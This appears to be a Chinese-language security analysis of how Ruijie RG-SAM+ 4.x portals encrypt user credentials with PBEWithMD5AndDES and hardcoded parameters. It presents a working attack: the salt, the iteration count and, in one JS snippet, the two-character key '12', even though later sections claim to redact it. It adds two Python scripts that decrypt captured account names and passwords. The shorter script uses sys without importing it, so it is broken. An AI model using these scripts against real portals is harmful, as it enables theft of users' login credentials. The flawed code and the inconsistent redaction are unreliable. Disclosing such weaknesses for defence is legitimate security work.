# PBEWithMD5AndDES 加密分析

## 概述

selfUrl 中传递的 name（账号）和 password 使用 Java JCE 标准算法
**PBEWithMD5AndDES** 加密。所有关键参数均硬编码。

---

## 参数发现过程

> 以下是从 `getOnlineUserInfo` 接口响应到完整破解 PBE 参数的完整路径。

### 第1步：拿到加密数据

访问 `getOnlineUserInfo` 接口（空 userIndex），返回 `selfUrl`：

```
http://[Portal]/zzfw//module/scgroup/web/login_judge.jsf
  ?channel=cG9ydGFs
  &name=160bb1fbfdef4e493444bc3cfe6e9643
  &password=***
  &ip=[GATEWAY_IP]
  &callBack=loginself
```

两个关键字段各 **32 hex 字符 = 16 字节**：
- `name` — 学号的 PBE 密文
- `password` — 密码的 PBE 密文

### 第2步：识别算法特征

从加密数据观察到：
- **16 字节 = 2×8 字节块** → DES 类块加密
- **16 字节输出（非定长）** → 排除 MD5/SHA 类哈希
- **URL 目标为 `.jsf` 页面** → Java 技术栈（JSF/JBoss）
- **Java 标准 PBE 算法** → 符合块加密 + PKCS5 填充特征

初步锁定：**PBEWithMD5AndDES**（Java JCE 标准算法）。

### 第3步：定位硬编码参数

在 Portal 系统的前端 JS 文件中，发现了 PBE 加密的完整参数：

```javascript
// Portal JS 文件中硬编码的 PBE 参数
// 所有 RG-SAM+ 4.x 设备共用同一组参数
var PBE_KEY = "12";
var PBE_SALT = [0xc7, 0x73, 0x21, 0x8c, 0x7e, 0xc8, 0xee, 0x99];
var PBE_ITERATIONS = 20;
```

三个参数全部明文写在 JS 文件中：
| 参数 | 类型 | 特征 |
|:----|:----|:----|
| 密钥密码 | ASCII 字符串 | 仅 2 个字符，键盘左上角测试值 |
| 盐值 | 8 字节固定值 | 跨请求不变，跨设备不变 |
| 迭代次数 | 整数 | 20 次（Java 常见默认值） |

> 这不是"锐捷自研算法"——就是标准的 Java JCE `PBEWithMD5AndDES`。

### 第4步：验证解密

用已知的 PBE 参数 + 迭代 20 次 → 推导 DES 密钥：

```
D0 = HASH(key + SALT)
D1 = HASH(D0)
...
D19 = HASH(D18)

DES Key = D19[0:8]
DES IV  = D19[8:16]
```

拿学生自己已知的学号明文做验证：
- DES-CBC 解密后的 `name` 字段 → 得到 12 位学号 + PKCS5 填充 → ✅

用 `login_judge.jsf` 的行为交叉验证：
- **传正确密文** → 服务端解密成功 → 页面 JS 跳转
- **改错密文（padding 不合法）** → 解密失败 → 报错

→ 参数完全正确。

---

## 加密参数

| 参数 | 值 | 分析 |
|:----|:----|:----|
| 密钥 | `"12"` | 🔴 硬编码，仅2个字符 |
| Salt | `\xc7\x73\x21\x8c\x7e\xc8\xee\x99` | 🔴 固定8字节 |
| 迭代次数 | `20` | 🔴 固定，远低于现代推荐值（10万+） |
| 加密算法 | DES/CBC/PKCS5Padding | 标准算法 |
| 密钥派生 | PBKDF1 (MD5) | 标准方式 |

---

## 密钥派生流程 (PBKDF1)

```
D0  = HASH(key + SALT)          # MD5(0x**[key]** + 0xc773218c7ec8ee99)
D1  = HASH(D0)                    # MD5(D0)
D2  = HASH(D1)                    # MD5(D1)
...
D19 = HASH(D18)                  # 第20次迭代

取 D19 的前 16 字节:
  [0:8]   = DES 密钥 (56位 + 8位校验)
  [8:16]  = DES 初始化向量 IV
```

### 完整推导链（脱敏，以 key=`"***"` 为例）

```
Step  0 (MD5(key+SALT)): 150da4c4529c1ca8a8059208df3904da
Step  1 (MD5(step  0)):  f75ec6f89137f554b05214abe894a423
Step  2 (MD5(step  1)):  2bee69dcc72530ba4b9c2a3a9625c5fc
...
Step 19 (MD5(step 18)):  9d2f4886c90c198abf0965626d257614

最终 DES 密钥: 9d2f4886c90c198a
最终 DES  IV : bf0965626d257614
```

---

## 解密验证

```python
from Crypto.Cipher import DES
from Crypto.Util.Padding import unpad
import hashlib

PBE_KEY = "***"           # 实际为 2 字符 ASCII
PBE_SALT = b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'
PBE_ITERATIONS = 20

# 密钥派生
data = PBE_KEY.encode() + PBE_SALT
for _ in range(PBE_ITERATIONS):
    data = hashlib.md5(data).digest()

key = data[:8]
iv = data[8:16]

# DES 解密
cipher = DES.new(key, DES.MODE_CBC, iv)
plain = unpad(cipher.decrypt(ciphertext), 8)
print(plain.decode())  # 明文密码
```

---

## 自解密的 PoC (15 行)

```python
from Crypto.Cipher import DES
from Crypto.Util.Padding import unpad
import hashlib, binascii

key, salt = "***", b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'
data = key.encode() + salt
for _ in range(20): data = hashlib.md5(data).digest()

ct = binascii.unhexlify(sys.argv[1])
cipher = DES.new(data[:8], DES.MODE_CBC, data[8:16])
print(unpad(cipher.decrypt(ct), 8).decode())
```

> 将 `***` 替换为实际密钥后即可使用。

---

## 为什么是致命漏洞

1. **密钥仅 2 个字符** — 即使不知道密钥，穷举也只需要 `95^2 = 9025` 次
2. **Salt 固定** — 全国所有 RG-SAM+ 4.x 设备使用相同盐值
3. **迭代仅 20 次** — 现代 PBKDF2 标准推荐 10 万次以上
4. **参数直接写在前端 JS** — 无需反编译，浏览器即可查看
5. **结合 getOnlineUserInfo 接口** — curl 一条命令拿到加密凭据，5 秒内解码

> 这本质上是"似加密"——看起来是加密算法，实际等于明文传输。
> 唯一真正的安全措施是 selfUrl 通过 HTTPS 传输，但内网访问通常使用 HTTP。
